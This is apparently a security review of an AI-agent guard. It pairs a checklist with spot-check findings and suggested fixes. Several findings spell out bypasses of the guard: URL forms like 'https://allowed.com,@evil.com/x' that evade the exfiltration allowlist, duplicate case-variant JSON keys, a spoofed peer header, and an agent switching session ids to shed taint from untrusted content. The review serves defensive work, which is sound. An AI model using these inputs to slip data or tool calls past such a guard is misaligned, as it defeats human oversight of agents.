### CRED: Credential broker and MCP OAuth (`guard/credentials.go`, `sigv4.go`, `mcpauth.go`, `core/app/credentials.go`, `cmd/cigua-broker`)

| ID | Check | Look at | From |
|---|---|---|---|
| CRED-01 ★ | Is every header that can carry the agent's own credential removed (Authorization, Proxy-Authorization, x-api-key, api-key, x-goog-api-key, Cookie, Ocp-Apim-Subscription-Key, X-Amz-Security-Token)? | `guard/credentials.go:98-99` | D12 |
| CRED-02 ★ | Does a request with no body (GET, stream open) on a credential route still get its credentials replaced or refused? | `guard.go:196`; `server.go` RequestHeaders | D12 |
| CRED-03 | Is the TTL capped at 15 minutes or less on every path, audience-bound, and cached per (agent, audience, tool, task)? | `core/app/credentials.go:79,125-134` | SEC-06 |
| CRED-04 | Does the minted credential reach only the gateway (ID-01), never a direct ext_proc caller? | `credentials.go:77-79` | A12 |
| CRED-05 | MCP OAuth: alg allowlist with `none` and HS* refused; exact `iss`; `aud` exact; exp and nbf with leeway from the injected clock; header-only token? | `mcpauth.go:160-279` | A17, T134 |
| CRED-06 ★ | Is a token in `?access_token=` or the body refused, rather than forwarded? Is RFC 9068 `typ: at+jwt` optionally checked? | `mcpauth.go:160` | T134 |
| CRED-07 | Are credential values, broker errors and OAuth codes kept out of the 403 body returned to the agent? | `guard/credentials.go:64` | SEC-06 |
| CRED-08 | Can `/v1/scan/message` on a credential route not exhaust another agent's mint rate limit? | broker rate limit | T110 |

### PLG: Plugin runtime and scanners (`adapters/outbound/pluginrt`, `plugins/*`)

| ID | Check | Look at | From |
|---|---|---|---|
| PLG-01 ★ | Is gRPC to plugins mTLS with a pinned plugin identity, or limited to loopback or a Unix socket? | `pluginrt/detectors.go:36-42`; `templates/guard.yaml:19` | G03, A12 |
| PLG-02 ★ | Are detection ids checked against the plugin's declared ids, scores clamped (NaN treated as 1), messages capped, and response size bounded explicitly? | `detectors.go:146` | A12 |
| PLG-03 ★ | Is a detector's `redacted_content` re-inspected or rebuilt from spans, never forwarded verbatim? | `inspect.go:338-351` | A12 |
| PLG-04 ★ | Is the span unit defined in `plugin.proto` (UTF-8 bytes) and does every SDK emit it? | `plugin.proto` `Span`; `sdk/python/.../detector.py:121`; `inspect.go:396` | — |
| PLG-05 ★ | Does a variant-only detection or a partial match ever produce a REDACT result that misses an instance? | `normalize.go:862-866`; `inspect.go:338-351` | ADR-0010 §3 |
| PLG-06 ★ | Is an empty plugin reply for a direction the plugin declares distinguishable from "clean" (a `checked_ids` field)? | `plugin.proto` (B43) | SEC-01 |
| PLG-07 | Can attacker traffic not push a plugin into the degraded state that every tenant shares (counting per cause; timeouts versus errors)? | `pluginrt/health.go:85-92` | A39 |
| PLG-08 ★ | Does the local container runner pass `--user`, `--pids-limit`, `--memory`, `--cpus` and a tmpfs, as well as `--network none --read-only --cap-drop ALL --security-opt no-new-privileges`? | `pluginrt/scanners.go:99-100` | SEC-02 |
| PLG-09 ★ | Pickle scanner: does STACK_GLOBAL use the two **stack** operands (not the last two strings seen), with MEMOIZE indexing correct? | `pickle-scanner/scanner.py:165-181` | V05, V06 |
| PLG-10 ★ | Does every skip report "not scanned" (oversize file, oversize member, unreadable or CRC-failing member, encrypted member, member past the limit, unknown legacy header)? | `scanner.py:259-261,365-371,398,404-407` | V05, V06 |
| PLG-11 ★ | Does picklescan run with `--strict`, and does the modelscan wrapper turn `skipped` and non-0/1 exit codes into findings? | `upstream-scanners/wrap.py:30-58` | V05, V06 |
| PLG-12 | Are multi-member gzip, bz2 and xz streams, zstd, 7z, joblib compressed arrays and `.pt2` covered or reported as unscanned? | `scanner.py:245` | V06, V09 |
| PLG-13 ★ | agent-config-scanner: no match caps that decoys can use up; launch commands unwrapped (`env`, `cmd /c`, `sh -c`, `.cmd`)? | `rules.go:215-218`; `structure.go:407`; `mcp.go:315-320` | A18 |
| PLG-14 ★ | Coraza: are more than 1,000 JSON leaves (SecArgumentsLimit) refused or flagged, are dotted paths made collision-free, and is an unclosed backtick in replies treated literally? | `coraza-detector/detector/detector.go:22-31,169,269-287` | V04 |
| PLG-15 ★ | Is libinjection-go at 0.3.7 or later and CRS at 4.25.2 or later? | `plugins/coraza-detector/go.mod` | V01, V02, V03 |

### SC: Supply chain and admission (`core/app/admit.go`, `adapters/outbound/kyverno`, `attest`, `registries`)

| ID | Check | Look at | From |
|---|---|---|---|
| SC-01 | Is the DSSE signature verified before the predicate is read? | `admit.go:30-45` | G26 |
| SC-02 ★ | Does `cigua admit` with no requirement deny (or require `--require`)? | `cmd/cigua/wire_supply.go:371`; `admission.rego` | §9 claim |
| SC-03 ★ | Are keyless identities exact: `subject` (not `subjectRegExp`), with a non-empty issuer, and wildcards refused? | `kyverno/render.go:136-139`; CRD validation | G23, V07 |
| SC-04 ★ | Are digests validated (`sha256:` plus 64 hex characters) before matching? | `admit.go:26,57` | — |
| SC-05 | Does `validationConfigurations` in the ImageValidatingPolicy force digest pinning, rather than relying on Kyverno defaults? | `render.go` | V07 |
| SC-06 ★ | Is the Kyverno chart pinned to a version that vendors cosign 3.1.6 or later, and is there an e2e case with both `payload` and `Payload` in an attestation? | `hack/e2e/phase3-admission.sh:59` | V07 |
| SC-07 | Does the DSSE decoder refuse case-variant and duplicate keys? | `attest/dsse.go` | V07 |
| SC-08 | Does model-signing verification fail on any file outside the manifest? | `attest/model.go:96-101` | — |
| SC-09 | Does the model fetcher check addresses after DNS on the connection it uses, drop credentials on cross-host redirects, and is `FuzzSafeRelPath` run in CI? | `adapters/outbound/registries`; Makefile `fuzz` | SEC-03, T176 |
| SC-10 | Are SPIRE, Kyverno, cosign and kind node images pinned to unaffected versions? | `hack/e2e/*`; `compat.yml` | V07, V08, V18 |
| SC-11 | Do the Python plugin floors exclude known-vulnerable versions (`torch>=2.15.0`, `transformers>=5.17.0`, `sentencepiece>=0.2.1`, `ctranslate2>=4.8.1`)? | `plugins/*/pyproject.toml` | V09, G41 |

### LOG: Logging, events and audit (`core/app/inspect.go`, `audit.go`, `httpapi`, `cmd`)

| ID | Check | Look at | From |
|---|---|---|---|
| LOG-01 ★ | Is every field copied from the request (request_id, session, parent session, agent, peer, route, model, tool, unverified `iss`) capped before it reaches logs, findings, decision events, OCSF and metrics? | `inspect.go:328-333`; `mcpauth.go:177`; `console.go:631`; broker `server.go:90` | G01, B57, B58 |
| LOG-02 | Is no prompt, response, argument value, token or SVID in a log line, span, error or metric label? | grep of slog and fmt.Errorf call sites | SEC-06, SEC-09 |
| LOG-03 | Does evidence truncation cut on UTF-8 boundaries? | `support.go:64` | SEC-09 |
| LOG-04 ★ | Is every change written to the audit log only after it is validated, including plan replacement? | B129; `api.go:535-542` | SEC-12 |
| LOG-05 | Does audit verification detect reordering, duplicate sequence numbers, modified records and a missing tail after the last checkpoint, and does the console verify anchor receipts? | `audit.go:55-59,172-184`; `worm.go:97` | T120 |
| LOG-06 | Is the CloudEvents ingest on the store authenticated (B46)? | store `/` | T164 |

### OP: Operator and CRDs (`adapters/inbound/k8s`, `api/`, `deploy/helm`)

| ID | Check | Look at | From |
|---|---|---|---|
| OP-01 ★ | Are policy objects read only from the policy namespace, or limited to identities in their own namespace? | `k8s/guardconfig.go` (four `List` calls) | G26, G27 |
| OP-02 ★ | Can an AgentQuarantine label or deprive pods only in its own namespace? | `k8s/quarantine.go:52,71` | G27 |
| OP-03 ★ | Is the operator's ConfigMap, pod-patch and Workflow access limited to its namespace, with the cache scoped (`DefaultNamespaces`/`ByObject`)? | `files/role.yaml:7-64`; `cmd/cigua-operator/main.go` | G24, G25 |
| OP-04 | Are there no wildcard verbs or resources, no cluster-wide Secrets, and no escalate, bind or impersonate? | chart RBAC | G24 |
| OP-05 | Is `automountServiceAccountToken: false` set where the pod needs no API access (worker, guard in memory mode)? | chart | SEC-17 |
| OP-06 ★ | Do CRD fields copied into policies have `maxLength`, `maxItems`, enums and CEL (agents, names, targetRef, keyless identities, `flow.mode`, classes)? | `api/v1alpha1/types.go` | G29 |
| OP-07 | Is every generated webhook or policy `Fail`/`Enforce`, and are the namespace exclusions taken from the release namespace? | `kyverno/render.go:89-95` | G28 |
| OP-08 | Are ownerReferences only within one namespace? | reconcilers | G30 |

### CON: Concurrency and state (`core/app`, `adapters/outbound/store`, `flowstore`, `kubestate`)

| ID | Check | Look at | From |
|---|---|---|---|
| CON-01 ★ | Is the in-memory grant claim atomic (check and increment under one lock)? | `grants.go:110-125,183-196` | SEC-01 |
| CON-02 ★ | Is a grant's budget counted per grant, not per (grant, session)? | `grants.go:208`; `kubestate.go:345` | — |
| CON-03 | Are approvals CAS in memory and in kubestate, and consumed before forwarding? | `store/approvals.go:104`; `kubestate.go:161-163`; `toolcall.go:74-77` | T15 |
| CON-04 | Is the pending-approval cap atomic (B88)? | `approvals.go` | T182 |
| CON-05 ★ | Does a quarantine store read error keep the last known list, rather than lifting quarantines (B80)? | `quarantine.go:209-211` | G31 |
| CON-06 | Does every security TTL use the injected `ports.Clock`? | grep `time.Now` in `core/app` | G12 |
| CON-07 | Are all per-replica stores bounded with no eviction of live security state, and is the multi-replica risk shown at install? | flowstore, plans, approvals; `guard.flowRouting` | B138 |
| CON-08 | Is the grant `uses` map pruned? | `grants.go:185-193` | — |

### AIS: AI-generated-code smells (all security paths)

| ID | Check | Look at | From |
|---|---|---|---|
| AIS-01 ★ | Does every error branch on a path that can act end in block, with no fallback to raw text, clean or allow? | `guard.go:280-283`; `protocol.go:694,1238-1240`; `quarantine.go:209-211`; `normalize.go:848-850`; `scanner.py:368-371` | G05, G31 |
| AIS-02 ★ | Does each security test fail when the protection is removed? Any test whose helper does nothing, or that re-implements the code under test as its oracle? | `bypass_test.go:21-22`; `sse_test.go:17-41` | G34, G35 |
| AIS-03 ★ | Do tests assert the safe outcome, not the fail-open one (for example "bomb gives no finding")? | `pickle-scanner/test_scanner.py:113` | G35 |
| AIS-04 ★ | Does every fuzz target run in CI? | Makefile `fuzz` (missing: `FuzzQueryCredential`, `FuzzDecodeReplies`, `FuzzSafeRelPath`, `FuzzParseRef`) | SEC-03 |
| AIS-05 | Is there no TODO, FIXME or XXX in security paths? | repo-wide grep | G37 |
| AIS-06 ★ | Is each fact defined once (host parsing, `modelRoles`, normalization, glob semantics, credential header list), with a drift test? | `flow.go:129`, `protocol.go:577`; `exfil.go`; `structure.go:355` | G36 |
| AIS-07 ★ | Does every security claim in the docs have a test that checks it? (§6 lists 25 that do not.) | docs vs code | G39 |
| AIS-08 | In PRs written by agents, did any security-test expectation change, get deleted or get skipped without a stated reason? | PR diff | G38 |
| AIS-09 | Are plugins with security roles (ml-detectors) tested at all? | `plugins/ml-detectors` (no tests) | G06 |

## 4. Spot-check results

The checklist in section 3 was applied to the eleven areas of `docs/security-critical-code.md` first, then to the areas that page does not cover. Of the 143 items, 77 failed or could not be verified (★ in section 3). They are listed below with file and line.

- **Marks** are as in "How this was done": V means the lines were re-read; A means a review agent reported it and it was not re-read; P means plausible, but it needs a test or an e2e run.
- **Backlog:** where a failure was already in `docs/backlog.md` before the review, that B-number is given. Every new failure is now a backlog row (B144–B210) that names its spot-check id.
- **Diffs** are suggestions only. None is applied. Each needs a failing test first, as in the "Tests" column of section 5.

### Note on risk 10

An unknown `flow.mode` turns flow control off only on loaders that bypass the CRD enum. The AgentPolicy CRD has `+kubebuilder:validation:Enum=approve;strict;monitor` (V: `api/v1alpha1/agent_types.go:18`), so the Kubernetes API server refuses `block`. The config-directory and CLI path goes through `convert.go:161-163`, which copies any string, and `flow.rego` holds nothing for a value other than `strict` or `approve` (V). Risk 10 stands for file-based deployments only.

### 4.1 Runtime guard (critical-code area 1)

| Spot-check | Item | Where | What the code does | Mark | Backlog |
|---|---|---|---|---|---|
| **S-PAR-1** | PAR-06, PAR-17, AIS-01 | `adapters/inbound/guard/guard.go:270-283` | A reply that fails strict parsing and is not NDJSON is inspected as one raw-text RESPONSE segment, and the error is dropped. Several things follow from that one path. Tool calls in that reply are never authorized. An MCP `tools/call` result in that reply is labelled `model`, not untrusted (`flow.go:120`), so its values never taint the session. A Python MCP client still reads it: `json.loads` on bytes accepts a UTF-8 BOM, UTF-16/32 and `NaN`. The comment on `readResponse` (`guard.go:244-246`) says an unreadable reply "is never forwarded (SEC-01)". | V (path); P (client acceptance per Python docs) | — |
| **S-PAR-2** | PAR-08 | `guard/protocol.go:1046-1080` | `isSSE` strips a leading BOM to detect a stream, but `sseEvents` does not, so a first line `﻿data: {...}` is skipped. Lines are split only on `\n`, so a stream framed with bare `\r` (valid in WHATWG) is one long line that does not start with `data:`. Both cases drop events the browser and SDK parsers read. | V | — |
| **S-PAR-3** | PAR-09 | `guard.go:266-267` | `Content-Type: text/event-stream` alone selects SSE parsing. A JSON body with that type yields no `data:` lines, so nothing is inspected or authorized. A client that ignores the type, or sniffs JSON, reads it all. | V (code); P (clients) | — |
| **S-PAR-4** | PAR-10 | `protocol.go:361-363`, `:1330-1338` | `callTypes` has no `local_shell_call`, `shell_call`, `computer_call` or `apply_patch_call`. In Chat streams only `tool_calls[].function` is read, then `p.skipTree(tc)` skips the whole entry, so a `custom` tool call (`{"type":"custom","custom":{...}}`) is neither authorized nor inspected. ADR-0015 §4 says every tool-call shape is authorized. | V | — |
| **S-PAR-5** | PAR-05 | `protocol.go:292-293` | The duplicate-key check compares names exactly, so `{"method":"ping","Method":"tools/call"}` passes. The guard reads `method` while an MCP go-sdk server before 1.9.0 (CVE-2026-27896) folds case, with the last key winning. Keys containing `\u0000` are also accepted. | V (code); P (depends on the server's parser) | — |
| S-PAR-6 | PAR-11 | `protocol.go:589-682`, `:1442-1475` | A body, SSE `data:` or NDJSON line that is a top-level JSON string is not walked as text. | A | — |
| S-PAR-7 | PAR-12 | `protocol.go:817-839` | multipart, urlencoded and octet-stream uploads get raw-text inspection only, with no part split for the extractor. | A | — |
| S-PAR-8 | PAR-07 | walkers at `protocol.go:585`, `:747`, `:1440` | No depth budget. SEC-04 names "decode depth"; `encoding/json` caps at 10,000 levels, and the recursive walkers run after that. | A | — |
| S-PAR-9 | PAR-02 | `extproc/server.go:210`, `:207-219` (`header`) | `header()` returns the first non-empty value of a repeated header, so only the first `Content-Encoding` line is decoded. | V (code); P (Envoy passes repeated entries) | — |
| S-PAR-10 | PAR-13 | `extproc/server.go:103-126`; `proxy/proxy.go:41` | Upgrade and CONNECT are not refused explicitly. | A | — |
| S-PAR-11 | PAR-04 | `proxy/proxy.go:123` | The proxy reads the whole response with no limit (`io.ReadAll(resp.Body)`; the request side at `:53` is limited). | V | B64 |

**Suggested diffs (not applied):**

```diff
--- adapters/inbound/guard/guard.go   (S-PAR-1)
@@ func readResponse(...)
 	if events, ok := ndjsonEvents(body); ok {
 		return parseStream(reqFormat, events)
 	}
-	return &parsed{format: FormatText, segments: []segment{{dir: domain.DirectionResponse, text: string(body)}}}, nil
+	if f != FormatText || looksJSON(bytes.TrimPrefix(body, utf8BOM)) {
+		// A JSON reply the guard cannot read strictly may still be read by a
+		// lenient client (BOM, UTF-16, NaN): never forward it (SEC-01).
+		return nil, fmt.Errorf("%w: reply is not strict JSON", errMalformed)
+	}
+	return &parsed{format: FormatText, segments: []segment{{dir: domain.DirectionResponse, text: string(body)}}}, nil
```

To keep the same behaviour for plain-text replies on MCP routes, label the fallback segment `DirectionToolResult` when `reqFormat` is MCP, so that it is untrusted and fails closed.

```diff
--- adapters/inbound/guard/protocol.go   (S-PAR-2)
 func sseEvents(body []byte) [][]byte {
+	body = bytes.TrimPrefix(body, utf8BOM) // WHATWG: one leading BOM is ignored
+	body = bytes.ReplaceAll(body, []byte("\r\n"), []byte("\n"))
+	body = bytes.ReplaceAll(body, []byte("\r"), []byte("\n")) // bare CR ends a line too
 	...
-	for _, line := range bytes.Split(body, []byte("\n")) {
-		line = bytes.TrimRight(line, "\r")
+	for _, line := range bytes.Split(body, []byte("\n")) {
```

The same change is needed in the windowed boundary finder (`stream.go:210`, A).

```diff
--- adapters/inbound/guard/guard.go   (S-PAR-3)
 	case isSSE(contentType, body):
-		return parseStream(reqFormat, sseEvents(body))
+		events := sseEvents(body)
+		if len(events) == 0 && len(bytes.TrimSpace(body)) > 0 {
+			// Labelled a stream but carries no events: read it as a document,
+			// as a client that ignores the label would.
+			break
+		}
+		return parseStream(reqFormat, events)
```

```diff
--- adapters/inbound/guard/protocol.go   (S-PAR-4)
 var callTypes = map[string]bool{
 	"tool_use": true, "server_tool_use": true, "mcp_tool_use": true,
 	"function_call": true, "mcp_call": true, "custom_tool_call": true,
+	"local_shell_call": true, "shell_call": true, "computer_call": true, "apply_patch_call": true,
 }
@@ stream: OpenAI chat chunks
 		for _, tc := range arr(delta["tool_calls"]) {
 			tm := obj(tc)
-			fn := obj(tm["function"])
+			fn := obj(tm["function"])
+			if fn == nil {
+				fn = obj(tm["custom"]) // {"type":"custom","custom":{"name","input"}}
+			}
 			sc := s.call("chat/" + ci + "/" + strconv.Itoa(intOf(tm["index"])))
-			s.fragment(sc, fn, "name", "arguments")
+			s.fragment(sc, fn, "name", firstKey(fn, "arguments", "input"))
```

The same change is needed in the non-streamed Chat walker (`protocol.go:761`, A). A `computer_call` has an `action` object, not `arguments`, so `addCall` needs that key as well.

```diff
--- adapters/inbound/guard/protocol.go   (S-PAR-5)
 		if top.wantKey {
 			k, _ := tok.(string)
+			if strings.IndexByte(k, 0) >= 0 {
+				return true // "key\u0000" is a different key to some parsers only
+			}
+			k = strings.ToLower(k) // role/ROLE: case-folding parsers read one of them
 			if top.keys[k] {
```

### 4.2 Tool-call authorization and approval (area 2)

| Spot-check | Item | Where | What the code does | Mark | Backlog |
|---|---|---|---|---|---|
| **S-IFC-1** | IFC-01, IFC-15 | `guard/protocol.go:611-614`; `core/app/flow.go:120` | `resultTypes` (`web_fetch_tool_result`, `mcp_tool_result`, `code_execution_tool_result`, ...) become `DirectionToolResult` only when `o.request` is true. In a response, where provider-run tools return their results, they stay RESPONSE, and `ProvenanceOf` labels them `model`. A client tool call later in the same response is decided against a session that has not read untrusted content. | V | — |
| S-IFC-2 | IFC-02 | `flow.go:124` (`return domain.ProvUser`) | Request content with no role and no other fact is labelled `user`. Responses input items `function_call`, `reasoning` and `mcp_call` carry no role, so in explained mode model-written values explain arguments. That breaks amendment 2 §3, "model-written text never explains a value". | V (default); A (`protocol.go` emits role "" for those items) | — |
| **S-IFC-3** | IFC-10, IFC-11 | `flow.go:809-812` (`fields`), `:1015-1077` | `fields` splits on `,` and `;` before URL parsing. For `https://allowed.com,@evil.com/x` the code yields only `allowed.com`, while RFC 3986 and WHATWG resolve the host to `evil.com`. These forms yield no destination at all: `https:\\evil.com` (no `://`), `//evil.com/x` (the regex needs a leading letter or digit), `169.254.169.254/latest` (TLD `254`), `bücher.de` (non-ASCII), and `evil.zip/x` (TLD not in the 30-entry list). With no destination there is nothing off the allowlist, so only the taint rule is left. The unparseable `://` case is handled (`:1007-1009`). | V | — |
| S-IFC-4 | IFC-05 | `flow.go:446-448`, `:993` | Only values are hashed and parsed. Keys of free-form maps (`{"https://evil.com/x": 1}`) are not. | A | — |
| S-IFC-5 | IFC-06, IFC-07 | `adapters/outbound/flowstore/provenance.go:139-141`; `extproc/server.go:181` | The session id comes from `x-cigua-session`. A new id starts clean, so an agent that read untrusted content in session A can send the call as session B. Amendment 1 documents "Another session id ... does not inherit the taint" but not that the agent picks the id. | V (header); A (store) | B138 (replicas only) |
| **S-IFC-6** | ID-13 | `core/app/approvals.go:133`; `guard/protocol.go:304-311`, `:685-695` | Bodies and `arguments` strings are decoded with `json.Unmarshal` into `any`, so numbers become `float64`. `9007199254740993` and `9007199254740992` hash the same, so an approval for one covers the other, and the forwarded body keeps the original digits. `parseArgs` does not check for duplicate keys, so the approved arguments and those of a first-key-wins executor can differ. | V (code); P (executor) | — |
| S-CON-1 | CON-01 | `core/app/grants.go:110-125` (check), `:183-196` (`u.calls++`) | The check and the increment run under separate locks, so N concurrent calls can each pass the last-call check. §2 says a grant's last call cannot be spent twice. Kubestate is CAS and safe. | V | — |
| S-CON-2 | CON-02 | `grants.go:207-208` (`useKey`); `kubestate.go:345` | A policy grant's `maxCalls` is counted per (grant, agent, session). With a client-chosen session (S-IFC-5) that means no limit. | V; A (kubestate) | — |
| S-CON-3 | CON-05, AIS-01 | `core/app/quarantine.go:209-211` | A store `List` error returns `nil`, which lifts every stored quarantine. | V | B80 |
| S-ID-11 | ID-11 | `approvals.go:313` | `approver == a.Agent` compares a key name with a SPIFFE id, so it never matches when keys are used. An application key that also has approver rights, or that is bound to the agent's identity, can approve its own call. | V | — |
| S-ID-6 | ID-06 | `guard.go:451-455`; `protocol.go:875`; `extproc/server.go:184-187` | MCP `tools/call` has no server in the body. The guard uses `m.Peer`, which comes from `x-cigua-peer` or, failing that, `:authority`, and AgentPolicy matches on it. A client that sets `x-cigua-peer: trusted-server` gets that server's rules. | V | — |

**Suggested diffs (not applied):**

```diff
--- adapters/inbound/guard/protocol.go   (S-IFC-1)
-		if o.request && !o.result {
+		if !o.result && (o.request || resultTypes[ty]) {
 			ty, _ := str(t["type"])
 			r, hasRole := str(t["role"])
 			switch {
 			case resultTypes[ty], resultKeys[parentKey], hasRole && (r == "tool" || r == "function"):
 				dir, role, o.result, o.origin = domain.DirectionToolResult, "", true, ""
```

Also classify Responses output items `mcp_call` (its `output`), `web_search_call`, `file_search_call` (`results`), `code_interpreter_call` (`outputs`) and Gemini `groundingMetadata` as tool results. Add each to `TestProvenanceEveryEntryPath`. Question Q3 asks whether the guard should also refuse these tools.

```diff
--- core/app/flow.go   (S-IFC-2)
 	case c.Direction == domain.DirectionResponse, c.Direction == domain.DirectionToolCall, modelRoles[c.Attributes[AttrRole]]:
 		return domain.ProvModel
+	case c.Attributes[AttrRole] == "" && c.Attributes[AttrPartKind] == "" && c.Direction == domain.DirectionPrompt && c.Attributes[AttrItemType] != "":
+		return domain.ProvModel // role-less history items (function_call, reasoning) are the model's
 	}
```

`AttrItemType` would be a new fact that the adapter reports. The label is still decided in the core, as amendment 1 requires.

```diff
--- core/app/flow.go   (S-IFC-3)
-// fields splits on white space, quotes, brackets, commas and semicolons.
-func fields(s string) []string {
+// destCandidates returns URL-like tokens split on white space only, so
+// userinfo with , ; ' ( is kept whole, then the old split for the rest.
+func destCandidates(s string) []string {
+	var out []string
+	for _, w := range strings.Fields(s) {
+		w = strings.ReplaceAll(w, `\`, "/") // WHATWG: backslash is a separator in special schemes
+		if strings.Contains(w, "://") || strings.HasPrefix(w, "//") || schemeColon(w) {
+			out = append(out, w)
+		}
+		out = append(out, fields(w)...)
+	}
+	return out
+}
@@ func urlHost(tok string) string {
-	if !strings.Contains(tok, "://") {
+	if strings.HasPrefix(tok, "//") {
+		tok = "https:" + tok
+	}
+	if !strings.Contains(tok, "://") {
 		return ""
 	}
@@ func bareHost(tok string) string {
+	if ip := net.ParseIP(strings.SplitN(strings.SplitN(tok, "/", 2)[0], ":", 2)[0]); ip != nil {
+		return ip.String() // bare IPv4/IPv6 with or without a path
+	}
+	if hasNonASCII(tok) && strings.Contains(tok, ".") {
+		return tok // IDN host: never allowlisted (core is stdlib-only, no IDNA)
+	}
-	if genericTLDs[tld] {
+	if genericTLDs[tld] || (len(tld) >= 2 && isAlpha(tld) && !fileExt[tld]) {
 		return host
 	}
```

`fileExt` lists the extensions that are not hosts (`pdf md txt csv json py go ...`). This turns the TLD list into a deny list of file extensions, which fails closed. Run every allowlisted destination through the same function (one parser for flow and exfil, IFC-11).

```diff
--- adapters/inbound/guard/protocol.go   (S-IFC-6)
 func decodeJSON(body []byte) (any, error) {
 	var doc any
-	if err := json.Unmarshal(body, &doc); err != nil {
+	dec := json.NewDecoder(bytes.NewReader(body))
+	dec.UseNumber() // integers above 2^53 keep their digits in the approval hash
+	if err := dec.Decode(&doc); err != nil || dec.More() {
 		return nil, errMalformed
 	}
@@ func parseArgs(v any) map[string]any {
 	case string:
 		m := map[string]any{}
-		if json.Unmarshal([]byte(a), &m) == nil {
+		if !hasDuplicateKeys([]byte(a)) && decodeNumbers([]byte(a), &m) == nil {
 			return m
 		}
```

Note that `json.Number` changes what Rego sees. Rego reads numbers as `json.Number` already, but check `toolcall.go` call sites that type-assert `float64`.

```diff
--- core/app/grants.go   (S-CON-1)
 	k := l.useKey(g, call)
 	u, ok := l.uses[k]
 	if !ok {
 		u = &grantUse{first: l.Clock.Now()}
 		l.uses[k] = u
 	}
+	if g.MaxCalls > 0 && u.calls >= g.MaxCalls {
+		return false // claimed by a concurrent call since Find: fail closed (SEC-01)
+	}
 	u.calls++
```

```diff
--- core/app/quarantine.go   (S-CON-3, B80)
 	es, err := store.List(ctx)
 	cancel()
 	if err != nil {
-		return nil
+		return q.lastStored // keep the last list read; never lift on a read error
 	}
+	defer func() { q.lastStored = out }()
```

```diff
--- core/app/approvals.go   (S-ID-11)
-func (s *Approvals) decideCheck(a domain.Approval, approver string, now time.Time) (...)
+func (s *Approvals) decideCheck(a domain.Approval, approver Approver, now time.Time) (...)
 	...
-	if approver == a.Agent {
+	if approver.Name == a.Agent || approver.MayActFor(a.Agent) {
 		return a, now, ErrSelfApproval
 	}
```

For S-ID-6 there is no small diff, because the right fix is in the gateway. Ask Envoy for the route or cluster (`request_attributes: ["xds.route_name", "xds.cluster_name"]` on the ext_proc filter) and take the MCP server name from `ProcessingRequest.attributes`. Read `x-cigua-peer` only behind a flag that says the gateway sets it. Check that the Envoy version Cigua targets fills these attributes for ext_proc.

### 4.3 Scan API authentication (area 3)

| Spot-check | Item | Where | What the code does | Mark | Backlog |
|---|---|---|---|---|---|
| **S-ID-4** | ID-08 | `adapters/inbound/httpapi/api.go:130-140` | The `auth` middleware refuses query keys but lets approver keys reach `/v1/scan`, `/v1/toolcall` and `/v1/plans`. An approver key with no identity pattern acts as any agent. §3 says the three kinds have disjoint rights. | V (middleware); A (any agent) | — |
| S-ID-9 | ID-09 | `httpapi/auth.go:98-101` | The loop keeps the **last** principal whose token matches, so a token listed as both an application key and an approver key resolves by list order, and nothing refuses it at start. | V | — |
| S-ID-10 | ID-10 | `auth.go:99` | `subtle.ConstantTimeCompare` on the raw tokens returns early when the lengths differ, which leaks the token length. Low risk. | V | — |
| S-ID-8 | ID-08 | `feedback.go:19` | Query keys can reach `/v1/feedback`. | A | — |

```diff
--- adapters/inbound/httpapi/api.go   (S-ID-4)
 		if p, has := principalOf(r); has && p.Query {
 			writeJSON(w, http.StatusForbidden, map[string]any{"error": "query keys are read-only: they can only search"})
 			return
 		}
+		if p, has := principalOf(r); has && p.Approver && !p.Application {
+			writeJSON(w, http.StatusForbidden, map[string]any{"error": "approver keys decide approvals; they cannot scan or act for an agent"})
+			return
+		}
--- adapters/inbound/httpapi/auth.go   (S-ID-9, S-ID-10)
+	tokDigest := sha256.Sum256([]byte(tok))
 	for _, p := range a.principals() {
-		if subtle.ConstantTimeCompare([]byte(tok), []byte(p.Token)) == 1 {
+		if subtle.ConstantTimeCompare(tokDigest[:], p.digest[:]) == 1 {
 			found, ok = p, true
 		}
 	}
+// ParsePrincipals: refuse a token that appears in two lists (start-up error).
```

The approver middleware is mounted per route, so check which routes use `a.auth` before applying the first hunk.

### 4.4 MCP authorization (area 4)

| Spot-check | Item | Where | What the code does | Mark | Backlog |
|---|---|---|---|---|---|
| S-CRED-6 | CRED-06 | `guard/mcpauth.go:160` | A token in `?access_token=` or in the body is not refused (RFC 6750 §2.3 allows only the header for this design). It is forwarded as-is. RFC 9068 `typ: at+jwt` is not checked. | A | — |

```diff
--- adapters/inbound/guard/mcpauth.go   (S-CRED-6)
+	if q := queryParam(m.Path, "access_token"); q != "" {
+		return refused(http.StatusBadRequest, "invalid_request", "token in query string")
+	}
```

### 4.5 Credentials (area 5)

| Spot-check | Item | Where | What the code does | Mark | Backlog |
|---|---|---|---|---|---|
| **S-CRED-1** | CRED-01 | `guard/credentials.go:97-99` | `dropAgentCredentials` removes `authorization`, `x-api-key`, `api-key`, `x-goog-api-key`, `proxy-authorization` and three AWS headers. It does not remove `cookie` or `ocp-apim-subscription-key` (Azure APIM), so an agent's own key in either one reaches the provider next to the minted credential. That is the "upload with your own key" pattern (D12). | V | — |
| S-CRED-2 | CRED-02 | `guard.go:196`; `extproc/server.go` RequestHeaders | Replacement runs on the request body. A request with no body (GET, stream open) has no body phase in BUFFERED mode, so nothing is stripped or minted for it. | A; P (Envoy) | — |
| S-CRED-3 | CRED-07 | `guard/credentials.go:64` | `"no upstream credential: " + err.Error()` puts the broker error in the 403 returned to the agent. | V (code); P (what errors contain) | — |
| S-CRED-4 | CRED-04 | `credentials.go:77-79` | The minted credential goes back in the ext_proc header mutation to whoever opened the stream. See S-ID-1. | V | — |

```diff
--- adapters/inbound/guard/credentials.go   (S-CRED-1, S-CRED-3)
 func dropAgentCredentials(out *Outcome) {
-	out.RemoveHeaders = append(out.RemoveHeaders, "authorization", "x-api-key", "api-key", "x-goog-api-key", "proxy-authorization",
+	out.RemoveHeaders = append(out.RemoveHeaders, "authorization", "x-api-key", "api-key", "x-goog-api-key", "proxy-authorization",
+		"cookie", "ocp-apim-subscription-key", "anthropic-api-key", "openai-api-key",
 		"x-amz-security-token", "x-amz-date", "x-amz-content-sha256")
@@
 	case err != nil:
-		reason = "no upstream credential: " + err.Error()
+		reason = "no upstream credential" // details go to the guard log, not the agent
+		e.Log.Warn("mint failed", "agent", capField(m.Agent), "audience", cr.Audience, "err", err)
```

For S-CRED-2, either inject on the `RequestHeaders` phase when the route has a credential binding, or refuse a body-less request on such a route.

### 4.6 Policy bundle (area 6)

| Spot-check | Item | Where | What the code does | Mark | Backlog |
|---|---|---|---|---|---|
